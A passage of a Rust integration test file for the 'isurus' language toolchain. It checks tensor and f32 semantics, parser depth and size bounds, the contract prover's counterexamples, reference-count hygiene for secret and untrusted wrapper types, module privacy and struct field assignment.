        String::from_utf8_lossy(&run.stderr)
    );
    let stdout = String::from_utf8_lossy(&run.stdout).replace("\r\n", "\n");
    assert_eq!(stdout, "OK:isurus-hw-secret\nTAMPER_ERR\n");

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v28_f32_and_shaped_tensors_runtime() {
    let tmp = std::env::temp_dir().join(format!("isurus_v28_tensor_{}.isr", std::process::id()));
    std::fs::write(
        &tmp,
        r#"mod tensor_v28

fn main() -> unit uses [IO] {
    let a: f32 = 1.5
    let b: f32 = 2.25
    print_f32(a + b)
    print_f32(a * b)
    print_f32(-a)
    print_f32(f32_abs(-b))
    print_i64(f32_to_i64(a + b))
    print(f32_to_str(f64_to_f32(f32_to_f64(f64_to_f32(3.5)))))
    print_bool(a < b)

    let filled: tensor[f32, 2, 3] = tensor_fill(2.0)
    print_i64(filled.rank())
    print_i64(filled.len())
    print_i64(filled.dim(0))
    print_i64(filled.dim(1))
    print_f32(filled.get(1, 2))

    let mut m: tensor[f32, 2, 2] = tensor_zeros()
    m.set(0, 0, 1.0)
    m.set(0, 1, 2.0)
    m.set(1, 0, 3.0)
    m.set(1, 1, 4.0)
    let mut id: tensor[f32, 2, 2] = tensor_zeros()
    id.set(0, 0, 1.0)
    id.set(1, 1, 1.0)

    let p: tensor[f32, 2, 2] = m.matmul(id)
    print_f32(p.get(0, 0))
    print_f32(p.get(0, 1))
    print_f32(p.get(1, 0))
    print_f32(p.get(1, 1))

    let v: tensor[f32, 2] = tensor_fill(1.5)
    let mv: tensor[f32, 2] = m.matvec(v)
    print_f32(mv.get(0))
    print_f32(mv.get(1))
    print_f32(mv[1])

    let s: tensor[f32, 2, 2] = m.add(id)
    let d: tensor[f32, 2, 2] = s.sub(id).scale(2.0).relu()
    print_f32(s.sum())
    print_f32(d.get(1, 1))
    let flat: vec[f32] = d.to_vec()
    print_i64(flat.len())
    let rebuilt: tensor[f32, 2, 2] = tensor_from_vec(flat)
    print_f32(rebuilt.get(0, 1))
}
"#,
    )
    .unwrap();

    let fmt = Command::new(isurus_bin()).arg("fmt").arg(&tmp).output().unwrap();
    assert!(fmt.status.success(), "fmt: {}", String::from_utf8_lossy(&fmt.stderr));
    let check = Command::new(isurus_bin()).args(["check", "--ai"]).arg(&tmp).output().unwrap();
    assert!(check.status.success(), "check: {}", stdout_norm(&check));
    let out = Command::new(isurus_bin()).arg("run").arg(&tmp).output().unwrap();
    let _ = std::fs::remove_file(&tmp);
    assert!(out.status.success(), "run: {}", String::from_utf8_lossy(&out.stderr));
    assert_eq!(
        stdout_norm(&out).trim(),
        [
            "3.75", "3.375", "-1.5", "2.25", "3", "3.5", "true",
            "2", "6", "2", "3", "2",
            "1", "2", "3", "4",
            "4.5", "10.5", "10.5",
            "12", "8", "4", "4",
        ]
        .join("\n")
    );
}

#[test]
fn v28_f32_and_tensor_static_errors() {
    let cases = [
        ("bad_elem", "let t: tensor[str, 2] = tensor_zeros()", "E202_TYPE_MISMATCH"),
        ("bad_dim", "let t: tensor[f32, 0] = tensor_zeros()", "E102_PARSE_ERROR"),
        ("bad_rank", "let t: tensor[f32, 1, 1, 1, 1, 1, 1, 1, 1, 1] = tensor_zeros()", "E202_TYPE_MISMATCH"),
        ("fill_type", "let t: tensor[f32, 2] = tensor_fill(1)", "E202_TYPE_MISMATCH"),
        ("matmul_shape", "let a: tensor[f32, 2, 3] = tensor_zeros()\nlet b: tensor[f32, 2, 2] = tensor_zeros()\nlet c = a.matmul(b)", "E202_TYPE_MISMATCH"),
        ("matvec_shape", "let a: tensor[f32, 2, 3] = tensor_zeros()\nlet v: tensor[f32, 2] = tensor_zeros()\nlet c = a.matvec(v)", "E202_TYPE_MISMATCH"),
        ("immutable_set", "let t: tensor[f32, 2] = tensor_zeros()\nt.set(0, 1.0)", "E203_IMMUTABLE_ASSIGN"),
        ("from_vec_len", "let t: tensor[f32, 2, 2] = tensor_from_vec([1.0, 2.0, 3.0])", "E202_TYPE_MISMATCH"),
        ("bad_index_rank", "let t: tensor[f32, 2, 2] = tensor_zeros()\nlet x = t[0]", "E202_TYPE_MISMATCH"),
        ("missing_io", "let x: f32 = 1.0\nprint_f32(x)", "E204_MISSING_CAPABILITY"),
    ];
    for (name, body, diagnostic) in cases {
        let tmp = std::env::temp_dir().join(format!("isurus_v28_{name}_{}.isr", std::process::id()));
        std::fs::write(&tmp, format!("mod {name}\nfn main() uses [IO] {{\n{body}\n}}\n")).unwrap();
        // missing_io must be checked without IO capability
        if name == "missing_io" {
            std::fs::write(&tmp, format!("mod {name}\nfn main() {{\n{body}\n}}\n")).unwrap();
        }
        let out = Command::new(isurus_bin()).args(["check", "--ai"]).arg(&tmp).output().unwrap();
        let _ = std::fs::remove_file(&tmp);
        let json = stdout_norm(&out);
        assert_eq!(out.status.code(), Some(1), "{name}: {json}");
        assert!(json.contains(diagnostic), "{name}: {json}");
    }
}

#[test]
fn v28_tensor_runtime_traps() {
    let cases = [
        ("get_oob", "let t: tensor[f32, 2] = tensor_fill(1.0)\nprint_f32(t.get(2))", 102),
        ("set_oob", "let mut t: tensor[f32, 2] = tensor_zeros()\nt.set(-1, 1.0)", 102),
        ("axis_oob", "let t: tensor[f32, 2] = tensor_zeros()\nprint_i64(t.dim(1))", 102),
        ("from_vec_oob", "let v: vec[f32] = [1.0, 2.0, 3.0]\nlet t: tensor[f32, 2] = tensor_from_vec(v)\nprint_f32(t.get(0))", 102),
    ];
    for (name, body, code) in cases {
        let tmp = std::env::temp_dir().join(format!("isurus_v28_trap_{name}_{}.isr", std::process::id()));
        std::fs::write(&tmp, format!("mod trap_{name}\nfn main() uses [IO] {{\n{body}\n}}\n")).unwrap();
        let out = Command::new(isurus_bin()).arg("run").arg(&tmp).output().unwrap();
        let _ = std::fs::remove_file(&tmp);
        assert_eq!(out.status.code(), Some(code), "{name}: {}", String::from_utf8_lossy(&out.stderr));
    }
}

#[test]
fn roadmap10_bounded_parsers_reject_gracefully() {
    use std::fs;
    let dir = std::env::temp_dir().join(format!("isurus_r10_bounds_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();

    // Oversized TOML (> 65536 lines) stored in a file so C compilers don't choke on huge literals
    let big_toml_path = dir.join("big.toml");
    let mut big_toml = String::with_capacity(66_000 * 10);
    for i in 0..65_540 {
        big_toml.push_str(&format!("k{} = 1\n", i));
    }
    big_toml.push_str("target = \"hit\"\n");
    fs::write(&big_toml_path, &big_toml).unwrap();
    let big_toml_isurus_path = big_toml_path.to_str().unwrap().replace('\\', "/");

    let deep_arr_64 = format!("{}1{}", "[".repeat(64), "]".repeat(64));
    let deep_arr_65 = format!("{}1{}", "[".repeat(65), "]".repeat(65));
    let deep_obj_65 = format!(
        "{}1{}",
        "{\"a\":".repeat(65),
        "}".repeat(65)
    );
    let deep_obj_65_escaped = deep_obj_65.replace('\"', "\\\"");

    let src_path = dir.join("bounds.isr");
    let code = format!(
        r#"mod r10_bounds

fn main() -> unit uses [IO, FS.Read] {{
    // JSON depth boundary: 64 allowed, 65 rejected cleanly
    print_bool(json_is_valid("{deep_arr_64}"))
    print_bool(json_is_valid("{deep_arr_65}"))
    print_bool(json_is_valid("{deep_obj_65_escaped}"))
    match json_obj_get("{deep_obj_65_escaped}", "a") {{
        Some(_) => print("bad_obj_get"),
        None => print("obj_get_none"),
    }}
    match json_get_str("{deep_obj_65_escaped}", "a") {{
        Some(_) => print("bad_get_str"),
        None => print("get_str_none"),
    }}
    match json_array_len("{deep_arr_65}") {{
        Some(_) => print("bad_arr_len"),
        None => print("arr_len_none"),
    }}

    // CSV column bounds: >= 4096 and < 0 return None cleanly
    match csv_parse_field("a,b,c", 4096) {{
        Some(_) => print("bad_csv_high"),
        None => print("csv_high_none"),
    }}
    match csv_parse_field("a,b,c", -1) {{
        Some(_) => print("bad_csv_neg"),
        None => print("csv_neg_none"),
    }}

    // TOML oversized (> 65536 lines) returns None cleanly
    match fs_read("{big_toml_isurus_path}") {{
        Ok(doc) => match toml_get(doc, "", "target") {{
            Some(_) => print("bad_toml_big"),
            None => print("toml_big_none"),
        }},
        Err(e) => print(e),
    }}

    // TOML malformed unclosed quote with trailing backslash does not swallow next line
    match toml_get("bad = \"unclosed\\\nnext = \"ok\"\n", "", "missing") {{
        Some(_) => print("bad_toml_mal"),
        None => print("toml_mal_none"),
    }}
    print("done")
}}
"#
    );
    fs::write(&src_path, code).unwrap();

    let run = Command::new(isurus_bin())
        .args(["run", src_path.to_str().unwrap()])
        .output()
        .expect("run bounds.isr");
    let _ = fs::remove_dir_all(&dir);
    assert_eq!(
        run.status.code(),
        Some(0),
        "expected clean exit 0, stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(
        lines,
        vec![
            "true",
            "false",
            "false",
            "obj_get_none",
            "get_str_none",
            "arr_len_none",
            "csv_high_none",
            "csv_neg_none",
            "toml_big_none",
            "toml_mal_none",
            "done",
        ],
        "stdout:\n{out}"
    );
}

#[test]
fn roadmap10_interval_prover_and_counterexample() {
    use std::fs;
    let dir = std::env::temp_dir().join(format!("isurus_r10_prove_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();

    // 1. Valid bounded/clamping functions are proved statically (even without Z3)
    let ok_path = dir.join("ok.isr");
    fs::write(
        &ok_path,
        r#"mod r10_ok
pub fn clamp_port(port: i64) -> i64
    pre port >= 0
    post (out) => out >= 1 && out <= 65535
{
    if port < 1 {
        return 1
    }
    if port > 65535 {
        return 65535
    }
    return port
}
pub fn clamp_unit(x: i64) -> i64
    pre x >= -100 && x <= 100
    post (r) => r >= 0 && r <= 100
{
    if x < 0 {
        return 0
    }
    if x > 100 {
        return 100
    }
    return x
}
pub fn add_bounded(x: i64, y: i64) -> i64
    pre x >= 0 && x <= 10
    pre y >= 0 && y <= 20
    post (r) => r >= 0 && r <= 30
{
    return x + y
}
fn main() -> i64 { return 0 }
"#,
    )
    .unwrap();
    let ok_run = Command::new(isurus_bin())
        .args(["prove", "--ai", ok_path.to_str().unwrap()])
        .output()
        .expect("isurus prove ok");
    assert!(
        ok_run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&ok_run.stderr)
    );
    let ok_out = stdout_norm(&ok_run);
    assert!(ok_out.contains("\"ok\":true"), "out:\n{ok_out}");
    assert!(
        ok_out.contains("\"function\":\"clamp_port\",\"status\":\"proved\""),
        "out:\n{ok_out}"
    );
    assert!(
        ok_out.contains("\"function\":\"clamp_unit\",\"status\":\"proved\""),
        "out:\n{ok_out}"
    );
    assert!(
        ok_out.contains("\"function\":\"add_bounded\",\"status\":\"proved\""),
        "out:\n{ok_out}"
    );

    // 2. Violated post-contract yields a verified counterexample and exit(1)
    let bad_path = dir.join("bad.isr");
    fs::write(
        &bad_path,
        r#"mod r10_bad
pub fn bad_range(x: i64) -> i64
    pre x >= 0 && x <= 100
    post (r) => r >= 0 && r <= 50
{
    return x
}
fn main() -> i64 { return 0 }
"#,
    )
    .unwrap();
    let bad_run = Command::new(isurus_bin())
        .args(["prove", "--ai", bad_path.to_str().unwrap()])
        .output()
        .expect("isurus prove bad");
    assert_eq!(
        bad_run.status.code(),
        Some(1),
        "expected exit 1 on counterexample, stdout:\n{}",
        stdout_norm(&bad_run)
    );
    let bad_out = stdout_norm(&bad_run);
    assert!(bad_out.contains("\"ok\":false"), "out:\n{bad_out}");
    assert!(
        bad_out.contains("\"function\":\"bad_range\",\"status\":\"counterexample\""),
        "out:\n{bad_out}"
    );

    // 3. Branching bug where return interval overlaps post (passes check, caught by prove)
    let bad_clamp_path = dir.join("bad_clamp.isr");
    fs::write(
        &bad_clamp_path,
        r#"mod r10_bad_clamp
pub fn bad_clamp(x: i64) -> i64
    pre x >= -5 && x <= 10
    post (r) => r >= 0
{
    if x < 0 {
        return x + 2
    }
    return x
}
fn main() -> i64 { return 0 }
"#,
    )
    .unwrap();
    let bad_clamp_run = Command::new(isurus_bin())
        .args(["prove", "--ai", bad_clamp_path.to_str().unwrap()])
        .output()
        .expect("isurus prove bad_clamp");
    assert_eq!(
        bad_clamp_run.status.code(),
        Some(1),
        "expected exit 1 on counterexample, stdout:\n{}",
        stdout_norm(&bad_clamp_run)
    );
    let bad_clamp_out = stdout_norm(&bad_clamp_run);
    assert!(bad_clamp_out.contains("\"ok\":false"), "out:\n{bad_clamp_out}");
    assert!(
        bad_clamp_out.contains("\"function\":\"bad_clamp\",\"status\":\"counterexample\""),
        "out:\n{bad_clamp_out}"
    );

    let _ = fs::remove_dir_all(&dir);
}


#[test]
fn v27_wrapper_unwrap_rc_hygiene() {
    let src = r#"
mod v27_wrapper_rc
fn test_trust_str() -> i64 {
    let raw: str = str_concat("untrusted-", "payload")
    let u: untrusted[str] = untrusted(raw)
    let a: str = trust(u)
    let b: str = trust(u)
    return str_len(a) + str_len(b)
}
fn test_declassify_str() -> i64 {
    let raw: str = str_concat("top-", "secret")
    let s: secret[str] = secret(raw)
    let a: str = declassify(s)
    let b: str = declassify(s)
    return str_len(a) + str_len(b)
}
fn test_trust_vec() -> i64 {
    let v: vec[i64] = [1, 2, 3]
    let u: untrusted[vec[i64]] = untrusted(v)
    let a: vec[i64] = trust(u)
    let b: vec[i64] = trust(u)
    return a.len() + b.len()
}
fn test_declassify_reassign() -> i64 {
    let raw: str = str_concat("k-", "1")
    let s: secret[str] = secret(raw)
    let mut cur: str = str_concat("init-", "val")
    cur = declassify(s)
    cur = declassify(s)
    return str_len(cur)
}
pub fn main() uses [IO] {
    print_i64(test_trust_str())
    print_i64(test_declassify_str())
    print_i64(test_trust_vec())
    print_i64(test_declassify_reassign())
    print_i64(rc_live())
    print_i64(str_rc_live())
}
"#;
    let tmp = std::env::temp_dir().join(format!("isurus_v27_wrap_rc_{}.isr", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(isurus_bin())
        .args(["run", tmp.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_file(&tmp);
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec!["34", "20", "6", "3", "0", "0"], "out:\n{out}");
}

#[test]
fn v28_loader_private_helpers_no_collision() {
    let dir = std::env::temp_dir().join(format!("isurus_v28_loader_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    std::fs::write(
        dir.join("lib_a.isr"),
        r#"mod lib_a
struct Boxed { v: i64 }
fn helper(x: i64) -> i64 {
    let b: Boxed = Boxed { v: x + 1 }
    return b.v
}
pub fn run_a(x: i64) -> i64 {
    return helper(x)
}
"#,
    )
    .unwrap();

    std::fs::write(
        dir.join("lib_b.isr"),
        r#"mod lib_b
struct Boxed { v: i64 }
fn helper(x: i64) -> i64 {
    let b: Boxed = Boxed { v: x * 10 }
    return b.v
}
pub fn run_b(x: i64) -> i64 {
    return helper(x)
}
"#,
    )
    .unwrap();

    let main_ok = dir.join("main.isr");
    std::fs::write(
        &main_ok,
        r#"mod app
import lib_a
import lib_b
pub fn main() uses [IO] {
    print_i64(run_a(5))
    print_i64(run_b(5))
}
"#,
    )
    .unwrap();

    let run = Command::new(isurus_bin())
        .args(["run", main_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(stdout_norm(&run).trim(), "6\n50");

    // Root module must still NOT be able to call private helper directly
    let main_bad = dir.join("bad.isr");
    std::fs::write(
        &main_bad,
        r#"mod bad
import lib_a
pub fn main() uses [IO] {
    print_i64(helper(5))
}
"#,
    )
    .unwrap();
    let bad = Command::new(isurus_bin())
        .args(["check", "--ai", main_bad.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bad.status.success());
    let bad_out = stdout_norm(&bad);
    assert!(bad_out.contains("E201_UNKNOWN_SYMBOL"), "out:\n{bad_out}");
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v28_cli_cap_decoupled_from_env() {
    let dir = std::env::temp_dir().join(format!("isurus_v28_cli_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("isurus.toml"),
        r#"[package]
name = "cli_daemon"
version = "0.1.0"
entry = "main.isr"

[policy]
deny = ["Env"]
"#,
    )
    .unwrap();
    let main_p = dir.join("main.isr");
    std::fs::write(
        &main_p,
        r#"mod cli_daemon
pub fn main() uses [IO, CLI] {
    if cli_has_flag("ok") {
        print("cli_ok")
    } else {
        print("cli_missing")
    }
}
"#,
    )
    .unwrap();
    let run = Command::new(isurus_bin())
        .args(["run", main_p.to_str().unwrap(), "--", "--ok"])
        .output()
        .unwrap();
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(stdout_norm(&run).trim(), "cli_ok");
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v29_tcp_connect_timeout_builtin() {
    let dir = std::env::temp_dir().join(format!("isurus_v29_tcp_conn_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let p = dir.join("tcp_conn.isr");
    std::fs::write(
        &p,
        r#"mod tcp_conn
pub fn main() uses [IO, Net.Listen] {
    let fd: i64 = tcp_connect_timeout("127.0.0.1", 1, 50)
    print_bool(fd < 0)
}
"#,
    )
    .unwrap();
    let run = Command::new(isurus_bin())
        .args(["run", p.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_dir_all(&dir);
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(stdout_norm(&run).trim(), "true");
}

#[test]
fn v29_str_split_join_rc() {
    let dir = std::env::temp_dir().join(format!("isurus_v29_split_join_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let p = dir.join("split_join.isr");
    std::fs::write(
        &p,
        r#"mod split_join
fn run_test() uses [IO] {
    let parts: vec[str] = str_split("a,b,c,", ",")
    print_i64(parts.len())
    let j1: str = str_join(parts, "|")
    print(j1)
    let single: vec[str] = str_split("hello", "")
    print_i64(single.len())
    let j2: str = str_join(single, "-")
    print(j2)
}
pub fn main() uses [IO] {
    run_test()
    print_i64(rc_live())
    print_i64(str_rc_live())
}
"#,
    )
    .unwrap();
    let run = Command::new(isurus_bin())
        .args(["run", p.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_dir_all(&dir);
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    let out = stdout_norm(&run);
    assert_eq!(out.trim(), "4\na|b|c|\n1\nhello\n0\n0", "out:\n{out}");
}

#[test]
fn v30_struct_field_assign_and_rc() {
    let dir = std::env::temp_dir().join(format!("isurus_v30_field_assign_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    // 1. Mutable struct field assignment (i64 + str literal + borrowed alias + self-assign)
    let p_ok = dir.join("field_assign_ok.isr");
    std::fs::write(
        &p_ok,
        r#"mod field_assign_ok
struct Pair {
    n: i64,
    label: str,
}
fn run_test() uses [IO] {
    let mut p = Pair { n: 10, label: "init" }
    p.n = p.n + 5
    print_i64(p.n)
    p.label = "replaced"
    print(p.label)
    let other = "alias"
    p.label = other
    print(p.label)
    p.label = p.label
    print(p.label)
    let dyn_s = str_concat("hi_", "there")
    p.label = str_concat(dyn_s, "!")
    print(p.label)
    p.label = "done"
    print(p.label)
}
pub fn main() uses [IO] {
    run_test()
    print_i64(str_rc_live())
}
"#,
    )
    .unwrap();
    let run = Command::new(isurus_bin())
        .args(["run", p_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(
        stdout_norm(&run).trim(),
        "15\nreplaced\nalias\nalias\nhi_there!\ndone\n0"
    );

    // 2. Verify emit-c generates RC-safe swap with isurus_str_inc for borrowed alias and isurus_str_dec
    let emit = Command::new(isurus_bin())
        .args(["emit-c", p_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        emit.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&emit.stderr)
    );
    let c_src = stdout_norm(&emit);
    assert!(
        c_src.contains("isurus_str _isurus_next_s = other; isurus_str_dec(p.label); p.label = _isurus_next_s;"),
        "expected RC-safe immortal-elided swap for p.label = other"
    );
    assert!(
        c_src.contains("isurus_str _isurus_next_s = isurus_str_inc((p).label); isurus_str_dec(p.label); p.label = _isurus_next_s;"),
        "expected RC-safe self-swap for p.label = p.label"
    );

    // 3. Immutable struct field assignment -> E203_IMMUTABLE_ASSIGN
    let p_imm = dir.join("field_assign_imm.isr");
    std::fs::write(
        &p_imm,
        r#"mod field_assign_imm
struct S { x: i64 }
pub fn main() {
    let s = S { x: 1 }
    s.x = 2
}
"#,
    )
    .unwrap();
    let chk = Command::new(isurus_bin())
        .args(["check", p_imm.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk.status.success());
    let err = format!(
        "{}{}",
        String::from_utf8_lossy(&chk.stdout),
        String::from_utf8_lossy(&chk.stderr)
    );
    assert!(err.contains("E203_IMMUTABLE_ASSIGN"), "got:\n{err}");

    // 4. Unknown field -> E201_UNKNOWN_SYMBOL
    let p_unk = dir.join("field_assign_unk.isr");
    std::fs::write(
        &p_unk,
        r#"mod field_assign_unk
struct S { x: i64 }
pub fn main() {
    let mut s = S { x: 1 }
    s.nope = 2
}
"#,
    )
    .unwrap();
    let chk = Command::new(isurus_bin())
        .args(["check", p_unk.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk.status.success());
    let err = format!(
        "{}{}",
        String::from_utf8_lossy(&chk.stdout),
        String::from_utf8_lossy(&chk.stderr)
    );
    assert!(err.contains("E201_UNKNOWN_SYMBOL"), "got:\n{err}");

    // 5. Type mismatch -> E202_TYPE_MISMATCH
    let p_ty = dir.join("field_assign_ty.isr");
    std::fs::write(
        &p_ty,
        r#"mod field_assign_ty
struct S { x: i64 }
pub fn main() {
    let mut s = S { x: 1 }
    s.x = "bad"
}
"#,
    )
    .unwrap();
    let chk = Command::new(isurus_bin())
        .args(["check", p_ty.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk.status.success());
    let err = format!(
        "{}{}",
        String::from_utf8_lossy(&chk.stdout),
        String::from_utf8_lossy(&chk.stderr)
    );
    assert!(err.contains("E202_TYPE_MISMATCH"), "got:\n{err}");

    // 6. Taint preservation: secret[i64] -> i64 field rejected, untrusted[str] -> str field rejected
    let p_sec = dir.join("field_assign_secret.isr");
    std::fs::write(
        &p_sec,
        r#"mod field_assign_secret
struct S { x: i64 }
pub fn f(tok: secret[i64]) {
    let mut s = S { x: 1 }
    s.x = tok
}
pub fn main() {}
"#,
    )
    .unwrap();
    let chk = Command::new(isurus_bin())
        .args(["check", p_sec.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk.status.success());
    let err = format!(
        "{}{}",
        String::from_utf8_lossy(&chk.stdout),
        String::from_utf8_lossy(&chk.stderr)
    );
    assert!(err.contains("E202_TYPE_MISMATCH"), "got:\n{err}");

    let p_unt = dir.join("field_assign_untrusted.isr");
    std::fs::write(
        &p_unt,
        r#"mod field_assign_untrusted
struct S { msg: str }
pub fn f(raw: untrusted[str]) {
    let mut s = S { msg: "ok" }
    s.msg = raw
}
pub fn main() {}
"#,
    )
    .unwrap();
    let chk = Command::new(isurus_bin())
        .args(["check", p_unt.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk.status.success());
    let err = format!(
        "{}{}",
        String::from_utf8_lossy(&chk.stdout),
        String::from_utf8_lossy(&chk.stderr)
    );
    assert!(err.contains("E202_TYPE_MISMATCH"), "got:\n{err}");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v31_collection_rvalue_and_match_expr_rc() {
    let dir = std::env::temp_dir().join(format!(
        "isurus_test_v31_rc_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    std::fs::create_dir_all(&dir).unwrap();
    let p_ok = dir.join("rc_fixes.isr");
    std::fs::write(
        &p_ok,
        r#"
mod rc_fixes

fn test_all() uses [IO] {
    // 1. VecLit with owned str rvalues
    let mut v = [str_concat("a", "b"), str_concat("c", "d")]
    print(v[0])
    print(v[1])

    // 2. push/set with owned str rvalues
    v.push(str_concat("e", "f"))
    print(v[2])

    let mut m: map[str, str] = map[str, str]()
    m.set(str_concat("k", "1"), str_concat("v", "1"))
    match m.get("k1") {
        Some(val) => print(val),
        None => print("missing"),
    }

    // 3. Non-self reassignment for RC vec and map (must free previous buffer)
    v = [str_concat("x", "y")]
    print(v[0])
    m = map[str, str]()
    m.set(str_concat("k", "2"), str_concat("v", "2"))
    match m.get("k2") {
        Some(val) => print(val),
        None => print("missing"),
    }

    // 4. MatchExpr mixing borrowed and owned arms
    let existing = str_concat("kept_", "str")
    let r1: str = match m.get("k2") {
        Some(_) => existing,
        None => str_concat("new_", "str"),
    }
    let r2: str = match m.get("missing") {
        Some(_) => existing,
        None => str_concat("new_", "str"),
    }
    print(r1)
    print(r2)
}

pub fn main() uses [IO] {
    test_all()
    print_i64(rc_live())
    print_i64(str_rc_live())
}
"#,
    )
    .unwrap();

    let run = Command::new(isurus_bin())
        .args(["run", p_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(
        stdout_norm(&run).trim(),
        "ab\ncd\nef\nv1\nxy\nv2\nkept_str\nnew_str\n0\n0"
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn multilevel_field_assign_and_rc() {
    let dir = std::env::temp_dir().join(format!("isurus_multilevel_fa_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    // 1. 2-level and 3-level nested struct field mutation + self-swap + managed struct swap + ASan/UBSan
    let p_ok = dir.join("nested_fa_ok.isr");
    std::fs::write(
        &p_ok,
        r#"mod nested_fa_ok

struct Leaf {
    n: i64,
    s: str,
}

struct Mid {
    tag: str,
    leaf: Leaf,
}

struct Outer {
    mid: Mid,
}

fn run_test() uses [IO] {
    let mut o = Outer {
        mid: Mid {
            tag: str_concat("t", "0"),
            leaf: Leaf {
                n: 10,
                s: str_concat("init_", "val"),
            },
        },
    }

    // 2-level mutation (str)
    o.mid.tag = str_concat("t", "1")
    print(o.mid.tag)

    // 3-level mutation (primitive i64)
    o.mid.leaf.n = o.mid.leaf.n + 32
    print_i64(o.mid.leaf.n)

    // 3-level mutation (owned str -> owned str, then literal)
    o.mid.leaf.s = str_concat("hello_", "world")
    print(o.mid.leaf.s)

    // 3-level self-swap (must inc before dec!)
    o.mid.leaf.s = o.mid.leaf.s
    print(o.mid.leaf.s)

    // 3-level mutation to borrowed alias
    let alias = str_concat("ali", "ased")
    o.mid.leaf.s = alias
    print(o.mid.leaf.s)

    // 3-level mutation to immortal literal
    o.mid.leaf.s = "literal"
    print(o.mid.leaf.s)

    // 1-level managed struct swap
    let next_mid = Mid {
        tag: str_concat("m", "2"),
        leaf: Leaf {
            n: 99,
            s: str_concat("fresh_", "leaf"),
        },
    }
    o.mid = next_mid
    print(o.mid.tag)
    print_i64(o.mid.leaf.n)
    print(o.mid.leaf.s)
}

pub fn main() uses [IO] {
    run_test()
    print_i64(rc_live())
    print_i64(str_rc_live())
}
"#,
    )
    .unwrap();

    let emit = Command::new(isurus_bin())
        .args(["emit-c", p_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        emit.status.success(),
        "emit-c stderr:\n{}",
        String::from_utf8_lossy(&emit.stderr)
    );
    let c_path = dir.join("nested_fa_ok.c");
    let bin_path = dir.join("nested_fa_ok_asan");
    std::fs::write(&c_path, stdout_norm(&emit)).unwrap();

    let mut gcc_cmd = Command::new("gcc");
    gcc_cmd.args(["-std=c99", "-Wall", "-Wextra", "-Wno-unused-function", "-Werror"]);
    if cfg!(unix) {
        gcc_cmd.arg("-fsanitize=address,undefined");
    }
    let gcc = gcc_cmd
        .args([
            "-pthread",
            c_path.to_str().unwrap(),
            "-o",
            bin_path.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert!(
        gcc.status.success(),
        "gcc failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&gcc.stdout),
        String::from_utf8_lossy(&gcc.stderr)
    );

    let run = Command::new(&bin_path).output().unwrap();
    assert!(
        run.status.success(),
        "asan binary failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&run.stdout),
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(
        stdout_norm(&run).trim(),
        "t1\n42\nhello_world\nhello_world\naliased\nliteral\nm2\n99\nfresh_leaf\n0\n0"
    );

    // 2. Immutable root binding -> E203_IMMUTABLE_ASSIGN
    let p_imm = dir.join("nested_fa_imm.isr");
    std::fs::write(
        &p_imm,
        r#"mod nested_fa_imm
struct Leaf { n: i64 }
struct Mid { leaf: Leaf }
struct Outer { mid: Mid }
pub fn main() {
    let o = Outer { mid: Mid { leaf: Leaf { n: 1 } } }
    o.mid.leaf.n = 2
}
"#,
    )
    .unwrap();
    let chk_imm = Command::new(isurus_bin())
